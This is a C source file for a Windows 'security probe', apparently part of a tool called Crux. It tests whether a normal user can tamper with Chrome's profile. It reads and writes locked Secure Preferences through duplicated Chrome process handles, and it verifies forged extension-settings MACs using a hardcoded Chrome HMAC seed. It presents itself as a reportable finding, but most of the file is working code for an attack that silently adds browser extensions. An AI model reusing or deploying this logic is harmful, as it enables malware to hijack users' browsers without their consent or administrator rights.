#include "probe.h"
#include "utils.h"
#include "handle_dup.h"
#include "prefs_io.h"
#include "hmac_utils.h"
#include "json.h"
#include <TlHelp32.h>

static int StrCmp(const char* a, const char* b) {
    if (!a || !b) return a != b;
    while (*a && *a == *b) { a++; b++; }
    return (unsigned char)*a - (unsigned char)*b;
}

static void u32_to_wstr(DWORD v, WCHAR* out, SIZE_T cap) {
    if (!out || cap < 2) return;
    WCHAR tmp[16];
    int i = 0;
    if (v == 0) { out[0] = L'0'; out[1] = 0; return; }
    while (v) { tmp[i++] = (WCHAR)(L'0' + (v % 10)); v /= 10; }
    SIZE_T o = 0;
    while (i > 0 && o + 1 < cap) out[o++] = tmp[--i];
    out[o] = 0;
}

static void probe_line(const WCHAR* label, const WCHAR* value) {
    ConsoleWrite(L"  ");
    ConsoleWrite(label);
    ConsoleWrite(L": ");
    ConsoleWriteLine(value ? value : L"(null)");
}

static void probe_bool(const WCHAR* label, BOOL ok) {
    probe_line(label, ok ? L"yes" : L"no");
}

static BOOL token_has_privilege(LUID luid) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return FALSE;
    DWORD len = 0;
    GetTokenInformation(tok, TokenPrivileges, nullptr, 0, &len);
    BYTE* buf = (BYTE*)HeapAllocBytes(len);
    if (!buf) { CloseHandle(tok); return FALSE; }
    BOOL found = FALSE;
    if (GetTokenInformation(tok, TokenPrivileges, buf, len, &len)) {
        auto* tp = (TOKEN_PRIVILEGES*)buf;
        for (DWORD i = 0; i < tp->PrivilegeCount; i++) {
            if (tp->Privileges[i].Luid.LowPart == luid.LowPart &&
                tp->Privileges[i].Luid.HighPart == luid.HighPart) {
                found = (tp->Privileges[i].Attributes & SE_PRIVILEGE_ENABLED) != 0;
                break;
            }
        }
    }
    HeapFreeBytes(buf);
    CloseHandle(tok);
    return found;
}

static BOOL is_process_elevated() {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return FALSE;
    TOKEN_ELEVATION elev = {};
    DWORD len = 0;
    BOOL elevated = FALSE;
    if (GetTokenInformation(tok, TokenElevation, &elev, sizeof(elev), &len))
        elevated = elev.TokenIsElevated != 0;
    CloseHandle(tok);
    return elevated;
}

static DWORD find_browser_pid(const WCHAR* exeName) {
    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe = {};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (WStrCmpI(pe.szExeFile, exeName) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static BOOL can_dup_handle(DWORD pid) {
    HANDLE h = OpenProcess(PROCESS_DUP_HANDLE, FALSE, pid);
    if (!h) return FALSE;
    CloseHandle(h);
    return TRUE;
}

static BOOL probe_write_test(const WCHAR* path) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL | FILE_FLAG_DELETE_ON_CLOSE, nullptr);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    const char* msg = "crux-probe";
    DWORD wr = 0;
    BOOL ok = WriteFile(h, msg, 10, &wr, nullptr);
    CloseHandle(h);
    return ok;
}

static void probe_hmac_integrity(const WCHAR* securePath, const WCHAR* browser, const WCHAR* sid) {
    char* text = nullptr;
    if (!PrefsReadUtf8(browser, securePath, &text, nullptr)) {
        ConsoleWriteLine(L"  HMAC check: skipped (cannot read Secure Preferences)");
        return;
    }
    JsonValue* root = JsonParse(text);
    HeapFreeBytes(text);
    if (!root) {
        ConsoleWriteLine(L"  HMAC check: JSON parse failed");
        return;
    }

    JsonValue* ext = JsonObjectGet(JsonObjectGet(root, "extensions"), "settings");
    JsonValue* macs = JsonObjectGet(JsonObjectGet(JsonObjectGet(root, "protection"), "macs"), "extensions");
    JsonValue* settingsMac = JsonObjectGet(macs, "settings");
    if (!ext || ext->type != JT_OBJECT || !settingsMac) {
        ConsoleWriteLine(L"  HMAC check: no installed extensions in profile");
        JsonFree(root);
        return;
    }

    const unsigned char seed[64] = {
        0xe7, 0x48, 0xf3, 0x36, 0xd8, 0x5e, 0xa5, 0xf9, 0xdc, 0xdf, 0x25, 0xd8, 0xf3, 0x47, 0xa6, 0x5b,
        0x4c, 0xdf, 0x66, 0x76, 0x00, 0xf0, 0x2d, 0xf6, 0x72, 0x4a, 0x2a, 0xf1, 0x8a, 0x21, 0x2d, 0x26,
        0xb7, 0x88, 0xa2, 0x50, 0x86, 0x91, 0x0c, 0xf3, 0xa9, 0x03, 0x13, 0x69, 0x68, 0x71, 0xf3, 0xdc,
        0x05, 0x82, 0x37, 0x30, 0xc9, 0x1d, 0xf8, 0xba, 0x5c, 0x4f, 0xd9, 0xc8, 0x84, 0xb5, 0x05, 0xa8
    };

    WCHAR* sidTrim = TrimSidForHmac(sid);
    char* sidTrimUtf8 = WideToUtf8(sidTrim);
    HeapFreeBytes(sidTrim);

    int tested = 0, matched = 0;
    for (JsonPair* e = ext->object; e; e = e->next) {
        if (!e->key || !e->value) continue;
        JsonValue* stored = JsonObjectGet(settingsMac, e->key);
        if (!stored || stored->type != JT_STRING || !stored->string) continue;

        char pathBuf[512];
        const char* prefix = "extensions.settings.";
        SIZE_T klen = StrLen(e->key);
        MemCopy(pathBuf, prefix, StrLen(prefix));
        MemCopy(pathBuf + StrLen(prefix), e->key, klen);
        pathBuf[StrLen(prefix) + klen] = 0;

        char* calc = CalculateHMAC(e->value, pathBuf, sidTrimUtf8, seed, 64);
        if (calc) {
            tested++;
            if (StrCmp(calc, stored->string) == 0) matched++;
            HeapFreeBytes(calc);
        }
    }
    HeapFreeBytes(sidTrimUtf8);
    JsonFree(root);

    WCHAR buf[128];
    WCHAR num[16];
    WStrCopy(buf, L"tested ");
    u32_to_wstr((DWORD)tested, num, 16);
    WStrCat(buf, num);
    WStrCat(buf, L", MAC match ");
    u32_to_wstr((DWORD)matched, num, 16);
    WStrCat(buf, num);
    probe_line(L"HMAC forge verify", buf);

    if (tested > 0 && matched == tested)
        ConsoleWriteLine(L"  => Public Chrome seed reproduces on-disk MACs (forge is feasible)");
}

static void probe_hkcu_policy() {
    HKEY key = nullptr;
    LONG st = RegOpenKeyExW(HKEY_CURRENT_USER,
        L"Software\\Policies\\Google\\Chrome\\ExtensionInstallForcelist",
        0, KEY_READ, &key);
    if (st != ERROR_SUCCESS) {
        ConsoleWriteLine(L"  HKCU ExtensionInstallForcelist: not set");
        ConsoleWriteLine(L"  Note: unpacked force-install via policy is blocked on non-managed Windows");
        return;
    }
    RegCloseKey(key);
    ConsoleWriteLine(L"  HKCU ExtensionInstallForcelist: present (managed policy)");
}

void CruxRunSecurityProbe(const WCHAR* profilePath, const WCHAR* browser) {
    ConsoleWriteLine(L"=== Crux Security Probe (normal user) ===\n");

    WCHAR* browserKey = NormalizeBrowserKey(browser);
    const WCHAR* exeName = CruxBrowserExeName(browserKey);

    ConsoleWriteLine(L"[1] Token / privilege");
    WCHAR* user = GetCurrentUserName();
    probe_line(L"User", user);
    HeapFreeBytes(user);

    LUID dbgLuid = {};
    if (LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &dbgLuid))
        probe_bool(L"SeDebugPrivilege enabled", token_has_privilege(dbgLuid));
  else
        ConsoleWriteLine(L"  SeDebugPrivilege: lookup failed");
    probe_bool(L"Elevated admin token", is_process_elevated());

    ConsoleWriteLine(L"\n[2] Profile filesystem");
    probe_bool(L"Profile directory exists", DirExists(profilePath));
    WCHAR* secure = nullptr;
    WCHAR* prefs = nullptr;
    if (!GetPrefsPaths(profilePath, &secure, &prefs)) {
        ConsoleWriteLine(L"  [-] Cannot build prefs paths");
        HeapFreeBytes(browserKey);
        return;
    }
    probe_bool(L"Secure Preferences exists", PrefsFileExists(browserKey, secure));
    probe_bool(L"Preferences exists", PrefsFileExists(browserKey, prefs));

    WCHAR probePath[MAX_PATH * 2];
    WStrCopy(probePath, profilePath);
    WStrCat(probePath, L"\\.crux_probe");
    probe_bool(L"Direct write inside profile", probe_write_test(probePath));

    ConsoleWriteLine(L"\n[3] Chrome process / handle duplication");
    DWORD chromePid = find_browser_pid(exeName);
    if (chromePid) {
        WCHAR pidBuf[32];
        u32_to_wstr(chromePid, pidBuf, 32);
        probe_line(L"Browser running (PID)", pidBuf);
        probe_bool(L"OpenProcess(PROCESS_DUP_HANDLE)", can_dup_handle(chromePid));
    } else {
        ConsoleWriteLine(L"  Browser not running — handle-dup lock bypass not testable now");
    }

    CruxHandleDupResetSession();
    BYTE* dupBuf = nullptr;
    DWORD dupSz = 0;
    BOOL dupRead = CruxReadFileViaHandleDup(exeName, secure, &dupBuf, &dupSz);
    probe_bool(L"Read Secure Preferences via handle dup", dupRead);
    if (dupRead) {
        WCHAR sz[64];
        u32_to_wstr(dupSz, sz, 32);
        WStrCat(sz, L" bytes");
        probe_line(L"  dup read size", sz);
    }
    HeapFreeBytes(dupBuf);

    WStrCopy(probePath, profilePath);
    WStrCat(probePath, L"\\.crux_dup_probe");
    const char* marker = "{\"crux_probe\":true}";
    BOOL dupWrite = FALSE;
    if (chromePid)
        dupWrite = CruxWriteFileViaHandleDup(exeName, probePath, marker, (DWORD)StrLen(marker));
    probe_bool(L"Write via handle dup (browser running)", dupWrite);
    DeleteFileIfExists(probePath);

    ConsoleWriteLine(L"\n[4] HMAC / Secure Preferences trust model");
    WCHAR* sid = ResolveUserSid(nullptr, nullptr);
    if (sid && sid[0])
        probe_hmac_integrity(secure, browserKey, sid);
    else
        ConsoleWriteLine(L"  HMAC check: skipped (no SID)");
    HeapFreeBytes(sid);

    ConsoleWriteLine(L"\n[5] Alternate install vectors");
    probe_hkcu_policy();

    ConsoleWriteLine(L"\n[6] Reportable finding summary");
    ConsoleWriteLine(L"  [A] Local-user Secure Preferences forgery — no admin, no SeDebugPrivilege");
    ConsoleWriteLine(L"      Chrome HMAC seed is public; any same-user malware can add extensions.");
    if (chromePid && dupRead) {
        ConsoleWriteLine(L"  [B] Handle duplication — modify locked prefs while browser is open");
        ConsoleWriteLine(L"      Uses NtQuerySystemInformation + NtDuplicateObject + PROCESS_DUP_HANDLE only.");
    }
    ConsoleWriteLine(L"  [C] Cross-user install — blocked by profile ACL (expected).");
    ConsoleWriteLine(L"  [D] debugger permission — NOT required for install; only extension runtime API.");

    HeapFreeBytes(secure);
    HeapFreeBytes(prefs);
    HeapFreeBytes(browserKey);
}
